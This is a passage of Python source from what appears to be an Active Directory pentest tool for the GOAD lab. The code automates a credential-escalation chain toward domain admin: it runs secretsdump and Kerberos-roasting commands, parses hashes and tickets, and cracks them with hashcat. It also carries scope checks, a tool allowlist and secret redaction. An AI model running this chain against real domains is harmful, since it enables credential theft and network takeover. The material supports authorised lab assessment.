                "SELECT * FROM entries WHERE source = 'wadcoms' AND name = ? COLLATE NOCASE",
                (name,)).fetchone()
            tech = next((t for t in techs_for(conn, row["id"]) if t["command"]), None) \
                if row else None
            if tech:
                token = executable_of(resolve_command(tech["command"].splitlines()[0]))
                if token and token not in ("export", "cd", "python", "python3"):
                    tools.add(token)
        # fallback templates name tools WADComs does not (certipy, impacket-rbcd)
        for chain in NEXT_STEPS.values():
            for _target, _hint, _recipes, example in chain:
                token = executable_of(resolve_command(example.splitlines()[0]))
                if token and token not in ("export", "cd", "python", "python3"):
                    tools.add(token)
        for tool in sorted(tools):
            if tool.lower().endswith(".exe"):
                item = {"tool": tool, "status": "windows-only", "path": ""}
            else:
                path = tool if Path(tool).is_file() else (shutil.which(tool) or "")
                item = {"tool": tool, "status": "found" if path else "missing",
                        "path": path}
            payload["tools"].append(item)
        emit("\nladder tooling")
        for item in payload["tools"]:
            shown = "windows-only" if item["status"] == "windows-only" \
                else (item["path"] or "MISSING")
            emit(f"  {item['tool']:<28} {shown}")
        emit("  (Rubeus.exe / Seatbelt.exe are Windows binaries \u2014 run those on the target host)")

    for dc in split_targets(args.dc):
        open_ports = {str(port): port_open(dc, port, 2.0) for port in (88, 389, 445)}
        payload["reachability"].append({"dc": dc, "ports": open_ports})
        if args.json:
            continue
        print(f"\nreachability {dc}")
        print("  (GOAD default DCs: 192.168.56.10-12, ports 88/389/445)")
        for port, is_open in open_ports.items():
            print(f"  {port:<5} {'open' if is_open else 'closed/unreachable'}")
    if args.json:
        print(json.dumps(payload, indent=2))


PROBE_PORTS = (88, 135, 389, 445, 5985)

# tools that drop into an interactive session instead of printing results
INTERACTIVE_TOOLS = ("psexec", "wmiexec", "smbexec", "atexec", "evil-winrm")


def is_interactive(cmd: str) -> bool:
    return any(t in Path(primary_executable(cmd)).name.lower()
               for t in INTERACTIVE_TOOLS)


REDACTED = "<redacted>"


def redact_command(cmd: str, values: dict | None = None) -> str:
    """Strip operator secrets before writing a command to a runbook.

    `values` catches the exact password/hash supplied to `session`; the regexes
    catch documented credential positions even when no values are known.
    """
    out = cmd or ""
    for key in ("password", "hash"):
        secret = (values or {}).get(key)
        if secret and len(str(secret)) >= 4:
            out = out.replace(str(secret), REDACTED)
    # -hashes aad3b...:NTHASH and --password 'secret'
    out = re.sub(r"(?i)(-hashes\s+:?)[0-9a-f]{32}", r"\1<ntlm-hash>", out)
    out = re.sub(r"(?i)(--?p(?:assword)?\s+)(['\"]?)([^'\"\s]+)(\2)",
                 lambda m: m.group(1) + m.group(2) + REDACTED + m.group(4), out)
    # -u user:password, DOMAIN/user:password@host and DOMAIN/user:'password'
    out = re.sub(r"(?i)(\s-(?:u|user)\s+[^:\s]+):([^\s'\"]+)",
                 lambda m: m.group(1) + ":" + REDACTED, out)
    out = re.sub(r"(?<=[^\s/:]):([^@\s'\"]+)(?=@)", ":" + REDACTED, out)
    out = re.sub(r"(?<=:)(['\"])([^'\"]+)(\1)",
                 lambda m: m.group(1) + REDACTED + m.group(3), out)
    return out


def _quote_replacement(value: str, left: str, right: str) -> str:
    """Quote a substituted value for the shell context it lands in."""
    value = str(value)
    if left == "'" and right == "'":
        return value.replace("'", "'\\''")
    if left == '"' and right == '"':
        return (value.replace("\\", "\\\\").replace('"', '\\"')
                .replace("$", "\\$").replace("`", "\\`"))
    return shlex.quote(value)


def _replace_token(text: str, token: str, value: str) -> str:
    pos = 0
    while True:
        idx = text.find(token, pos)
        if idx < 0:
            return text
        left = text[idx - 1] if idx else ""
        right = text[idx + len(token)] if idx + len(token) < len(text) else ""
        replacement = _quote_replacement(str(value), left, right)
        text = text[:idx] + replacement + text[idx + len(token):]
        pos = idx + len(replacement)


DOMAIN_RE = re.compile(r"^[A-Za-z0-9](?:[A-Za-z0-9._-]{0,252})$")
ENDPOINT_RE = re.compile(r"^[A-Za-z0-9][A-Za-z0-9.:_-]{0,252}$")


def validate_target(domain: str | None, dc: str | None = None,
                    host: str | None = None) -> None:
    """Refuse values that would be spliced into a shell command as syntax."""
    if domain and not DOMAIN_RE.match(domain):
        raise SystemExit(f"invalid domain: {domain!r}")
    for label, value in (("dc", dc), ("host", host)):
        for endpoint in split_targets(value):
            if not ENDPOINT_RE.match(endpoint):
                raise SystemExit(f"invalid {label}: {endpoint!r}")


def fill_vars(cmd: str, values: dict) -> tuple[str, list[str]]:
    """Fill the ladder's credential placeholders for the session."""
    out = cmd
    missing = []
    for token, key in (("password123", "password"), ("PASS", "password"),
                       ("2a3de7fe356ee524cc9f3d579f2e0aa7", "hash"),
                       ("c23b2e293fa0d312de6f59fd6d58eae3", "hash"),
                       ("NTHASH", "hash"), ("crt.pfx", "pfx"),
                       ("users.txt", "users_file"), ("usernames.txt", "users_file"),
                       ("tgt.ccache", "ccache"), ("svc.ccache", "ccache"),
                       ("out.ccache", "ccache")):
        if token in out:
            if values.get(key):
                out = _replace_token(out, token, str(values[key]))
            else:
                missing.append(key)
    for token, key in (("HOST", "host"), ("DOMAIN", "domain"), ("DC", "dc")):
        if re.search(rf"\b{token}\b", out):
            if values.get(key):
                out = re.sub(rf"\b{token}\b",
                             lambda m, v=str(values[key]), s=out: _quote_replacement(
                                 v, s[m.start() - 1] if m.start() else "",
                                 s[m.end()] if m.end() < len(s) else ""),
                             out)
            else:
                missing.append(key.lower())
    # ADCS / RBCD placeholders name the CA, template and target account; there
    # is no flag for them, so a step needing one is never run blind.
    for token in ("CA_IP", "CA_NAME", "TEMPLATE", "TARGET", "CONTROLLED$",
                  "MACHINE$"):
        if token in out:
            missing.append(token.rstrip("$").lower())
    # `DOMAIN/user` is a value; `/user:` and `--user:` are flag names.
    # `john` is the fixture username, but not part of a ticket-cache filename.
    user_re = re.compile(r"(?<=\w/)user\b|(?<![\w/:-])user\b(?!:)")
    if user_re.search(out) or re.search(r"\bjohn\b(?!\.ccache)", out):
        if values.get("user"):
            user = str(values["user"])
            def sub_user(match):
                left = out[match.start() - 1] if match.start() else ""
                right = out[match.end()] if match.end() < len(out) else ""
                return _quote_replacement(user, left, right)
            out = user_re.sub(sub_user, out)
            out = re.sub(r"\bjohn\b(?!\.ccache)", sub_user, out)
        else:
            missing.append("user")
    return out, sorted(set(missing))


# --- command execution policy ------------------------------------------------
#
# Ladder commands are untrusted input: they come from the index (upstream
# WADComs markdown) and from fallback templates, and they reach a shell=True
# runner. The policy is default-deny. Only reviewed executables run, Python
# runs only reviewed script names (never -c, -m or stdin), and a command the
# review cannot parse is refused instead of guessed at. Extend the lists only
# after reviewing the tool and its invocation surface.

PYTHON_EXECUTABLES = frozenset({"python", "python3"})

REVIEWED_PYTHON_SCRIPTS = frozenset({
    "addcomputer.py", "atexec.py", "dacledit.py", "finddelegation.py",
    "getnthash.py", "getnpusers.py", "getst.py", "gettgt.py",
    "gettgtpkinit.py", "getuserspns.py", "psexec.py", "rbcd.py",
    "secretsdump.py", "smbexec.py", "ticketer.py", "wmiexec.py",
})

REVIEWED_EXECUTABLES = REVIEWED_PYTHON_SCRIPTS | frozenset({
    # AD assessment tooling named by the ladder and common recipes
    "bloodhound-python", "bloodyad", "certipy", "crackmapexec",
    "enum4linux-ng", "evil-winrm", "hashcat", "john", "kerbrute",
    "ldapsearch", "lsassy", "mimikatz", "net", "netexec", "nxc",
    "printspoofer", "rpcclient", "rubeus", "safetykatz", "seatbelt",
    "sharphound", "sharpdump", "smbclient", "smbmap", "winpeas",
    # transport and local enumeration helpers
    "curl", "wget", "whoami",
})

# Shell builtins that only change the shell's own state; they start no process.
SHELL_NOOPS = frozenset({"cd", "export", "set", "unset"})

IMPPACKET_WRAPPER_RE = re.compile(r"^impacket-([a-z0-9_]+)$")
ENV_ASSIGNMENT_RE = re.compile(r"^[A-Za-z_][A-Za-z0-9_]*=")


class CommandPolicyError(RuntimeError):
    """A command was refused because it is not on the reviewed allowlist."""


def _executable_name(token: str) -> str:
    """Lowercase basename of a command word, without a trailing .exe."""
    name = token.replace("\\", "/").rsplit("/", 1)[-1].strip("'\"").lower()
    return name[:-4] if name.endswith(".exe") else name


def _under(path: Path, root: Path) -> bool:
    try:
        path, root = path.resolve(), root.resolve()
    except OSError:
        return False
    return path == root or root in path.parents


def _reviewed_python_script(token: str) -> str | None:
    """The reviewed script name for a Python argument, or None."""
    name = _executable_name(token)
    if name not in REVIEWED_PYTHON_SCRIPTS:
        return None
    if "/" in token.replace("\\", "/"):
        # A resolved impacket script lives under a known tool directory; any
        # other path could be a planted file with a reviewed-looking name.
        path = Path(token).expanduser()
        if not any(_under(path, Path(base)) for base in IMPPACKET_DIRS):
            return None
    return name


def _shell_segments(command: str) -> list[list[str]] | None:
    """Split a command line into shell segments, or None when unreviewable.

    Quotes are honoured, so `-p 'a;b'` stays one word. `;`, `&&`, `||`, `|`
    and `&` start a new segment, and redirections are dropped. Command and
    process substitution, heredocs, subshells, line breaks and unbalanced
    quotes are refused rather than guessed at.
    """
    segments: list[list[str]] = []
    words: list[str] = []
    word: list[str] = []
    quote = ""
    i, n = 0, len(command)

    def end_word() -> None:
        if word:
            words.append("".join(word))
            word.clear()

    def end_segment() -> None:
        end_word()
        if words:
            segments.append(list(words))
            words.clear()

    while i < n:
        ch = command[i]
        if quote == "'":
            if ch == "'":
                quote = ""
            else:
                word.append(ch)
            i += 1
        elif quote == '"':
            if ch == '"':
                quote = ""
                i += 1
            elif ch == "\\" and command[i + 1:i + 2] in ('"', "\\", "$", "`"):
                word.append(command[i + 1])
                i += 2
            elif ch == "`" or (ch == "$" and command[i + 1:i + 2] == "("):
                return None
            else:
                word.append(ch)
                i += 1
        elif ch in "'\"":
            quote = ch
            i += 1
        elif ch == "\\":
            nxt = command[i + 1:i + 2]
            if not nxt:
                return None
            if nxt in " \t;|&<>()'\"`$":
                word.append(nxt)
            else:  # keep Windows path separators literal
                word.append("\\" + nxt)
            i += 2
        elif ch == "`" or (ch == "$" and command[i + 1:i + 2] == "("):
            return None
        elif ch in "\r\n\0":
            return None
        elif ch.isspace():
            end_word()
            i += 1
        elif ch == "#" and not word:
            break
        elif ch in ";|&":
            end_segment()
            i += 2 if ch in "&|" and command[i + 1:i + 2] == ch else 1
        elif ch in "<>":
            if word and "".join(word).isdigit():
                word.clear()
            end_word()
            i += 1
            if command[i:i + 1] == ch:
                if ch == "<":
                    return None  # heredoc / here-string
                i += 1
            if command[i:i + 1] == "&":
                i += 1
                digits = re.match(r"\d+", command[i:])
                if not digits:
                    return None
                i += digits.end()
                continue
            while i < n and command[i].isspace():
                i += 1
            start, target_quote = i, ""
            while i < n:
                c = command[i]
                if target_quote:
                    if c == target_quote:
                        target_quote = ""
                    elif c == "\\" and target_quote == '"' and i + 1 < n:
                        i += 1
                elif c in "'\"":
                    target_quote = c
                elif c.isspace() or c in ";|&<>":
                    break
                elif c == "`" or (c == "$" and command[i + 1:i + 2] == "("):
                    return None
                i += 1
            if target_quote or i == start:
                return None
        elif ch in "()":
            return None
        else:
            word.append(ch)
            i += 1
    if quote:
        return None
    end_segment()
    return segments


def command_policy_violation(command: str) -> str | None:
    """First executable a shell would run that is not on the reviewed allowlist."""
    segments = _shell_segments(command)
    if segments is None:
        return "the command cannot be reviewed (quotes, substitution or line breaks)"
    for words in segments:
        while words and ENV_ASSIGNMENT_RE.match(words[0]):
            words = words[1:]
        if not words:
            continue
        exe = _executable_name(words[0])
        if exe in SHELL_NOOPS:
            continue
        if "/" in words[0].replace("\\", "/"):
            return f"{words[0]} is a path-qualified executable; put it on PATH"
        if exe in PYTHON_EXECUTABLES:
            script = next((a for a in words[1:]
                           if a in ("-c", "-m", "-") or not a.startswith("-")), None)
            if script in (None, "-", "-c", "-m"):
                return "python runs only reviewed script files (no -c, -m or stdin)"
            if _reviewed_python_script(script) is None:
                return f"{_executable_name(script)} is not a reviewed python script"
            continue
        wrapper = IMPPACKET_WRAPPER_RE.match(exe)
        if wrapper:
            if wrapper.group(1) + ".py" not in REVIEWED_PYTHON_SCRIPTS:
                return f"{wrapper.group(1)}.py is not a reviewed python script"
            continue
        if exe not in REVIEWED_EXECUTABLES:
            return f"{exe or words[0]} is not on the reviewed command allowlist"
    return None


def run_command(cmd: str, timeout: float) -> str:
    # shell pipelines are the point; risk class, scope, the prompt and the
    # reviewed allowlist gate them
    refused = command_policy_violation(cmd)
    if refused:
        raise CommandPolicyError(refused)
    proc = subprocess.run(cmd, shell=True, capture_output=True, text=True,  # nosec B602
                          timeout=timeout)
    return (proc.stdout or "") + (proc.stderr or "")


def run_command_result(cmd: str, timeout: float) -> tuple[str, int]:
    """Run a command and keep the exit status so callers can fail over."""
    refused = command_policy_violation(cmd)
    if refused:
        raise CommandPolicyError(refused)
    proc = subprocess.run(cmd, shell=True, capture_output=True, text=True,  # nosec B602
                          timeout=timeout)
    return (proc.stdout or "") + (proc.stderr or ""), proc.returncode


FAILOVER_HINTS = re.compile(
    r"connection refused|connection reset|timed out|timeout|unreachable|"
    r"no route to host|name or service not known|could not connect|"
    r"failed to connect|temporary failure in name resolution",
    re.I)


def run_with_failover(cmd: str, values: dict, candidates: dict, timeout: float):
    """Run a command, retrying against the other DCs/hosts if it fails.

    `candidates` maps a value key (`dc`, `host`) to the full endpoint list. Only
    endpoints whose current value is literally present in the command are
    retried, and `values` is updated with the endpoint that answered so the
    checkpoint records it.

    Returns `(output, exit_code, switch)` where `switch` is None or
    `(key, endpoint)` describing the successful retry.
    """
    output, code = run_command_result(cmd, timeout)
    if code == 0 or not FAILOVER_HINTS.search(output or ""):
        return output, code, None
    for key, endpoints in candidates.items():
        current = values.get(key)
        if not current or len(endpoints) < 2 or current not in cmd:
            continue
        for endpoint in endpoints:
            if endpoint == current:
                continue
            output, code = run_command_result(cmd.replace(current, endpoint), timeout)
            if code == 0:
                values[key] = endpoint
                return output, code, (key, endpoint)
    return output, code, None


def evidence_signals(output: str) -> list[dict]:
    """Individual proof signals, each with the rule and confidence it carries."""
    signals = []

    def add(rule, kind, value, confidence):
        signals.append({"rule": rule, "kind": kind, "value": value,
                        "confidence": confidence})

    match = re.search(r"\$krb5asrep\$\d+\$([^@$:]+)@", output)
    if match:
        add("asrep-principal", "user", match.group(1), 0.85)
    for pattern, key, rule, confidence in (
        (r"([^\s\"']+\.ccache)", "ccache", "ccache-file", 0.95),
        (r"\b([\w.-]+\.pfx)\b", "pfx", "pfx-file", 0.95),
        (r"(\$krb5tgs\$[^\s]+)", "tgs", "tgs-blob", 0.95),
        (r"(\$krb5asrep\$[^\s]+)", "asrep", "asrep-blob", 0.95),
        (r"(?i)got hash.*?\b([0-9a-f]{32})\b", "hash", "got-hash", 0.85),
        (r"(?i)\bNT hash.*?\b([0-9a-f]{32})\b", "hash", "nt-hash", 0.85),
    ):
        match = re.search(pattern, output)
        if match:
            add(rule, key, match.group(1), confidence)
    # secretsdump / lsassy style: account:rid:lmhash:nthash:::
    match = re.search(r"^([^:\s]+):\d+:[0-9a-fA-F]{32}:([0-9a-fA-F]{32}):::",
                      output, re.M)
    if match:
        add("secretsdump-line", "account", match.group(1), 0.95)
        add("secretsdump-line", "hash", match.group(2), 0.95)
    elif "(Pwn3d!)" in output:
        add("netexec-pwn3d", "shell", "pwn3d", 0.75)
    for name, pattern in (
        ("system", r"NT AUTHORITY\\SYSTEM"),
        ("seimpersonate", r"SeImpersonatePrivilege"),
        ("sedebug", r"SeDebugPrivilege"),
    ):
        if re.search(pattern, output, re.I):
            add("privilege-" + name, "local_admin", "privileged", 0.5)
    if re.search(r"(?im)^krbtgt:\d+:", output):
        add("krbtgt-hash", "domain_admin", True, 0.97)
    if re.search(r"(?i)dumping domain credentials", output):
        add("domain-dump-header", "domain_admin", True, 0.6)
    match = re.search(r"VALID USERNAME:\s*([^@\s]+)", output)
    if match:
        add("kerbrute-valid-user", "user", match.group(1), 0.9)
    match = re.search(r"\[\+\]\s+\S+\s+\S+\\([\w.$-]+)", output)
    if match:
        add("spray-valid-user", "user", match.group(1), 0.8)
    match = re.search(r"(?i)got hash for ['\"]?([^'\"@\s]+)@", output)
    if match:
        add("certipy-hash", "account", match.group(1), 0.85)
        add("certipy-hash", "user", match.group(1), 0.85)
    return signals


def evidence_confidence(signals: list[dict], kind: str) -> float:
    """Combined confidence for one evidence kind (independent rules multiply)."""
    remaining = 1.0
    for signal in signals:
        if signal["kind"] == kind:
            remaining *= 1.0 - float(signal["confidence"])
    return round(1.0 - remaining, 3)


def parse_evidence(output: str) -> dict:
    """What the command output proves you now hold."""
    evidence = {}
    for signal in evidence_signals(output):
        evidence[signal["kind"]] = signal["value"]
    return evidence


def crack_hash(digest: str, mode: int, wordlist: str, timeout: float) -> str:
    """Run hashcat on one hash and return the plaintext, or ''."""
    with tempfile.TemporaryDirectory() as tmp:
        hfile = Path(tmp) / "hash.txt"
        hfile.write_text(digest + "\n")
        pot = Path(tmp) / "pot"
        subprocess.run(["hashcat", "-m", str(mode), "-a", "0", str(hfile), wordlist,
                        "--potfile-path", str(pot), "--quiet"],
                       capture_output=True, text=True, timeout=timeout)
        show = subprocess.run(["hashcat", "-m", str(mode), str(hfile), "--show",
                               "--potfile-path", str(pot)],
                              capture_output=True, text=True, timeout=60)
    for line in (show.stdout or "").splitlines():
        if ":" in line:
            return line.rsplit(":", 1)[1].strip()
    return ""


def state_from_evidence(evidence: dict, state: str) -> str:
    if evidence.get("domain_admin"):
        return "domain_admin"
    if evidence.get("password"):
        return "password"
    if evidence.get("hash"):
        return "hash"
    if evidence.get("pfx"):
        return "pfx"
    if evidence.get("tgs"):
        return "tgs"
    if evidence.get("ccache"):
        return "tgt"
    if evidence.get("local_admin"):
        return "local_admin"
    if evidence.get("shell"):
        return "shell"
    if evidence.get("user"):
        return "username"
    if evidence.get("asrep"):
        return state          # crackable, but not a usable credential yet
    return state


def tail_lines(text: str, limit: int = 40) -> str:
    lines = (text or "").rstrip().splitlines()
    if len(lines) <= limit:
        return "\n".join(lines)
    return "\n".join([f"\u2026 {len(lines) - limit} earlier line(s)"] + lines[-limit:])


DEFAULT_AUTONOMOUS_MAX_STEPS = 25


def effective_max_steps(requested, autonomous: bool) -> int:
    """Return a finite default for unattended runs; preserve explicit operator limits."""
    limit = int(requested or 0)
    return DEFAULT_AUTONOMOUS_MAX_STEPS if autonomous and limit <= 0 else limit


@closes_connections
def cmd_session(args):
    """Walk the ladder, run each step, feed the output back, advance to the goal."""
    if args.safe and args.allow_changes:
        raise SystemExit("--safe and --allow-changes are mutually exclusive")
    autonomous = bool(getattr(args, "autonomous", False))
    if autonomous and not args.yes:
        raise SystemExit("--autonomous requires a separate explicit --yes acknowledgement")
    events_path = (Path(args.events).expanduser()
                   if getattr(args, "events", None) else None)
    max_steps = effective_max_steps(getattr(args, "max_steps", 0), autonomous)
    executed = 0
    skipped_policy = 0
    if getattr(args, "list_sessions", False):
        files = list_sessions()
        if not files:
            print("no saved sessions")
        for path in files:
            print(path.stem)
        return

    resumed = None
    if args.resume:
        resumed = load_session(args.resume)
        for key, value in (resumed.get("values") or {}).items():
            if hasattr(args, key) and not getattr(args, key):
                setattr(args, key, value)
        args.have = resumed.get("state") or args.have
        args.goal = resumed.get("goal") or args.goal
        if not args.runbook and resumed.get("runbook"):
            args.runbook = resumed["runbook"]

    values = {key: getattr(args, key, None) for key in
              ("domain", "user", "password", "hash", "pfx", "users_file",
               "ccache", "host")}
    dcs = split_targets(args.dc)
    if dcs:
        values["dc"] = choose_endpoint(dcs) if len(dcs) > 1 and not args.dry_run else dcs[0]
        if len(dcs) > 1 and not args.dry_run:
            print(f"[session] using DC {values['dc']} from {', '.join(dcs)}")
    if not values["domain"]:
        raise SystemExit("session needs --domain (e.g. sevenkingdoms.local)")
    if not values["dc"]:
        raise SystemExit("session needs --dc <ip>")
    hosts = split_targets(args.host)
    if len(hosts) > 1 and not args.dry_run:
        values["host"] = choose_endpoint(hosts, (5985, 445))
        print(f"[session] using host {values['host']} from {', '.join(hosts)}")
    state = ladder_key(args.have or "no_creds")
    if state not in NEXT_STEPS:
        raise SystemExit(unknown_state_message(args.have, NEXT_STEPS))

    goal = args.goal
    scopes = parse_scopes(args.targets)
    if not scopes and not args.dry_run:
        raise SystemExit("active session execution requires an explicit --targets allowlist")
    session_id = (getattr(args, "session_id", None)
                  or (resumed or {}).get("id")
                  or datetime.now().strftime("%Y%m%d-%H%M%S"))
    runbook = str(Path(args.runbook).expanduser() if args.runbook else RUNBOOK)

    def checkpoint():
        if args.no_save or args.dry_run:
            return
        save_session({"id": session_id, "state": state, "goal": goal,
                      "values": values, "runbook": runbook,
                      "artifacts": {k: values[k] for k in ("ccache", "hash", "pfx")
                                    if values.get(k)}})

    if resumed:
        print(f"[session] resumed {session_id} at {state}")
    checkpoint()
    seen = set()

    def record(event: str, **fields) -> None:
        """Append one redacted JSONL journal line, when a journal was asked for."""
        if not events_path:
            return
        payload = {"ts": datetime.now(timezone.utc).isoformat(timespec="seconds"),
                   "session": session_id, "event": event,
                   "state": state, "goal": goal}
        payload.update(fields)
        _append_private(events_path, json.dumps(payload, sort_keys=True) + "\n")

    def finish(code: int, reason: str) -> None:
        """Close the run with a verdict; only autonomous runs turn it into a status."""
        record("verdict", code=code, reason=reason)
        if not autonomous:
            return
        print(f"[session] verdict: {reason} (exit {code})")
        if code:
            raise SystemExit(code)

    record("start", have=state, domain=values["domain"], dc=values["dc"],
           host=values.get("host"), autonomous=autonomous)
    if not args.json:
        print(f"session: {state} -> {goal}  ({values['domain']} @ {values['dc']})")
        if scopes:
            print(f"scope:   {', '.join(scopes)}")
    if args.dry_run:
        _text, steps = print_ladder(state, args.service, domain=values["domain"],
                                    dc=values["dc"], host=values["host"], quiet=True)
        payload = []
        for step in steps:
            blocked = not risk_allowed(step.get("risk", "read"), args.safe,
                                       args.allow_changes)
            commands = []
            for cmd in step["commands"]:
                filled, missing = fill_vars(cmd, values)
                commands.append({"command": filled, "missing": missing})
                if not args.json and not blocked:
                    suffix = f"  (needs {', '.join(missing)})" if missing else ""
                    print(f"\n[{state} -> {step['target']}] {filled}{suffix}")
            if blocked and not args.json:
                why = "blocked by --safe" if args.safe else "use --allow-changes"
                print(f"\n[{state} -> {step['target']}] skipped: {step['risk']} step ({why})")
            payload.append({"target": step["target"], "hint": step["hint"],
                            "risk": step.get("risk", "read"), "blocked": blocked,
                            "commands": commands})
        if args.json:
            print(json.dumps({"schema_version": JSON_SCHEMA_VERSION,
                              "state": state, "goal": goal,
                              "domain": values["domain"], "dc": values["dc"],
                              "host": values.get("host"), "steps": payload},
                             indent=2))
        return finish(0, "dry-run")
    while True:
        _text, steps = print_ladder(state, args.service, domain=values["domain"],
                                    dc=values["dc"], host=values["host"], quiet=True)
        progressed = False
        for step in steps:
            target = ladder_key(step["target"])
            if (state, target) in seen:
                continue
            risk = step.get("risk", "read")
            if not risk_allowed(risk, args.safe, args.allow_changes):
                why = "blocked by --safe" if args.safe else "use --allow-changes"
                print(f"\n[{state} -> {target}] skipped: {risk} step ({why})")
                skipped_policy += 1
                record("skip", reason="risk", **{"from": state, "to": target},
                       risk=risk)
                continue
            for cmd in step["commands"]:
                filled, missing = fill_vars(cmd, values)
                exe = Path(primary_executable(filled)).name.lower()
                if missing or is_interactive(filled) or exe in ("hashcat", "john"):
                    continue
                if exe.endswith(".exe"):
                    continue
                violation = scope_violation(
                    values["domain"], [values["dc"], values.get("host")],
                    [filled], scopes)
                if violation:
                    print(f"\n[{state} -> {target}] skipped: {violation} is out of scope")
                    skipped_policy += 1
                    record("skip", reason="scope", **{"from": state, "to": target},
                           violation=violation)
                    continue
                refused = command_policy_violation(filled)
                if refused:
                    print(f"\n[{state} -> {target}] skipped: {refused}")
                    skipped_policy += 1
                    record("skip", reason="allowlist", **{"from": state, "to": target},
                           violation=refused)
                    continue
                if max_steps and executed >= max_steps:
                    return finish(3, "max-steps")
                executed += 1
                print(f"\n[{state} -> {target}] {filled}")
                if args.dry_run:
                    continue
                if not args.yes:
                    answer = input("run? [Y/n/q] ").strip().lower()
                    if answer in ("q", "quit"):
                        return finish(3, "operator-quit")
                    if answer == "n":
                        continue
                try:
                    output, code, switched = run_with_failover(
                        filled, values, {"dc": dcs, "host": hosts}, args.timeout)
                except subprocess.TimeoutExpired:
                    print("[session] timed out")
                    record("timeout", **{"from": state, "to": target},
                           command=(filled if args.no_redact
                                    else redact_command(filled, values)))
                    continue
                if switched:
                    key, endpoint = switched
                    print(f"[session] {key} failed over to {endpoint}")
                print(tail_lines(output))
                record("exec", **{"from": state, "to": target}, risk=risk, code=code,
                       command=(filled if args.no_redact
                                else redact_command(filled, values)))
                if not args.no_save:
                    append_pick(Path(args.runbook) if args.runbook
                                else RUNBOOK,
                                f"{state} -> {target}", "session",
                                step["target"], filled,
                                secrets=values, redact=not args.no_redact)

                signals = evidence_signals(output)
                evidence = parse_evidence(output)
                record("evidence", kinds=[signal["kind"] for signal in signals])
                if evidence.get("ccache"):
                    evidence["ccache"] = resolve_artifact_path(evidence["ccache"], values)
                if args.crack and (evidence.get("asrep") or evidence.get("tgs")):
                    digest = evidence.get("asrep") or evidence.get("tgs")
                    mode = 18200 if evidence.get("asrep") else 13100
                    print(f"[session] cracking mode {mode} with {args.wordlist} ...")
                    try:
                        plain = crack_hash(digest, mode, args.wordlist, args.timeout)
                    except (OSError, subprocess.SubprocessError):
                        plain = ""
                    if plain:
                        evidence["password"] = plain
                        print(f"[session] cracked: {plain}")
                    else:
                        print("[session] not cracked by that wordlist")
                new_state = state_from_evidence(evidence, state)
                # High-impact claims need corroboration; a single loose marker is
                # recorded as evidence but does not move the ladder by itself.
                if new_state in ("domain_admin", "local_admin"):
                    minimum = 0.95 if new_state == "domain_admin" else 0.7
                    score = evidence_confidence(signals, new_state)
                    if score < minimum:
                        print(f"[session] {new_state} evidence is weak "
                              f"({score:.2f} < {minimum}); keeping {state}")
                        new_state = state
                for key in ("ccache", "hash", "user", "password"):
                    if evidence.get(key) and key in values:
                        values[key] = evidence[key]
                if evidence.get("hash") and goal == "hash":
                    print(f"\n[session] captured NT hash for {evidence.get('account', '?')} "
                          f"\u2014 goal reached")
                    return finish(0, "goal-hash")
                if evidence.get("shell") and goal == "shell":
                    print("\n[session] got a shell marker \u2014 goal reached")
                    return finish(0, "goal-shell")
                if evidence.get("domain_admin") and goal == "domain_admin" \
                        and evidence_confidence(signals, "domain_admin") >= 0.95:
                    print("\n[session] captured krbtgt/domain hashes \u2014 domain_admin goal reached")
                    return finish(0, "goal-domain-admin")
                if evidence.get("local_admin") and goal == "local_admin" \
                        and evidence_confidence(signals, "local_admin") >= 0.7:
                    print("\n[session] local administrator context \u2014 goal reached")
                    return finish(0, "goal-local-admin")
                if new_state != state:
                    print(f"\n[session] advanced: {state} -> {new_state}")
                    record("advance", **{"from": state, "to": new_state})
                    if new_state == "tgt" and goal == "tgt":
                        print("[session] goal reached")
                        return finish(0, "goal-tgt")
                    seen.add((state, target))
                    state = new_state
                    checkpoint()
                    progressed = True
                    break
            if progressed:
                break
        if not progressed:
            print("\n[session] no further automatic progress.\n"
                  "  supply the missing value (--password/--hash/--user/--ccache) "
                  "or move on with: adkit ad --have <state> --next")
            code = 4 if executed == 0 and skipped_policy else 3
            reason = "policy-blocked" if code == 4 else "no-progress"
            return finish(code, reason)


def port_open(host: str, port: int, timeout: float = 2.0) -> bool:
    with socket.socket() as sock:
        sock.settimeout(timeout)
        try:
            sock.connect((host, port))
            return True
        except OSError:
            return False


def first_segment(cmd: str) -> str:
    """The command that actually runs, skipping `export ...;` and env prefixes."""
    for segment in cmd.split(";"):
        exe = executable_of(segment.strip())
        if exe and Path(exe).name not in ("export", "cd", "set", "source"):
            return segment.strip()
    return ""


def primary_executable(cmd: str) -> str:
    """First real executable on a line, skipping `export ...;` and env prefixes."""
    return executable_of(first_segment(cmd))


def ports_needed(cmd: str) -> list[int]:
    """Best-effort transport a ladder command needs, for the readiness check."""
    segment = first_segment(cmd)
    tool = Path(executable_of(segment)).name.lower()
    if not tool or tool.endswith(".exe"):
        return []
    if tool in ("nxc", "netexec", "crackmapexec"):
        words = [w.strip("'\"") for w in segment.split()]
        proto = next((w.lower() for w in words[1:] if w.lower() in
                      ("smb", "ldap", "winrm", "wmi", "mssql", "rdp", "ssh", "ftp")), "")
        ports = {"smb": {445}, "ldap": {389}, "winrm": {5985}, "wmi": {135},
                 "mssql": {1433}, "rdp": {3389}}.get(proto, {445})
        if any(flag in cmd for flag in ("--kerberoasting", "--asreproast")):
            ports.add(88)
        return sorted(ports)
    ports = set()
    # script-based tools: the executable is python3, so read the script name
    script = Path(next((w for w in segment.split()[1:] if w.endswith(".py")), "")).name
    if script in ("gettgtpkinit.py", "getnthash.py", "gets4uticket.py"):
        ports.add(88)
    if any(k in tool for k in ("getuserspns", "ldap", "adidnsdump")):
        ports.add(389)
    if any(k in tool for k in ("gettgt", "getst", "getuserspns", "getnpusers",
                               "kerbrute", "certipy", "ticketer")):
        ports.add(88)
    if any(k in tool for k in ("psexec", "secretsdump", "smb", "enum4linux", "lsassy",
                               "nxc", "netexec", "crackmapexec", "wmiexec")):
        ports.add(445)
    if "wmiexec" in tool:
        ports.add(135)
    if "winrm" in tool:
        ports.add(5985)
    return sorted(ports)


def command_verdict(cmd: str, open_ports: set | None) -> tuple[int, str]:
    """(rank, label) for one command: 0 is ready, higher is worse."""
    exe = primary_executable(cmd)
    name = Path(exe).name if exe else ""
    if name.lower().endswith(".exe"):
        return (3, "windows-only")
    if not exe:
        return (4, "no command")
    path = exe if Path(exe).is_file() else (shutil.which(exe) or "")
    if not path:
        return (2, f"missing {name}")
    if name.lower() in ("python", "python3"):
        # a raw python3 script only works if that script is actually here
        script = next((w for w in first_segment(cmd).split()[1:] if w.endswith(".py")), "")
        if script and not (Path(script).is_file() or shutil.which(Path(script).name)):
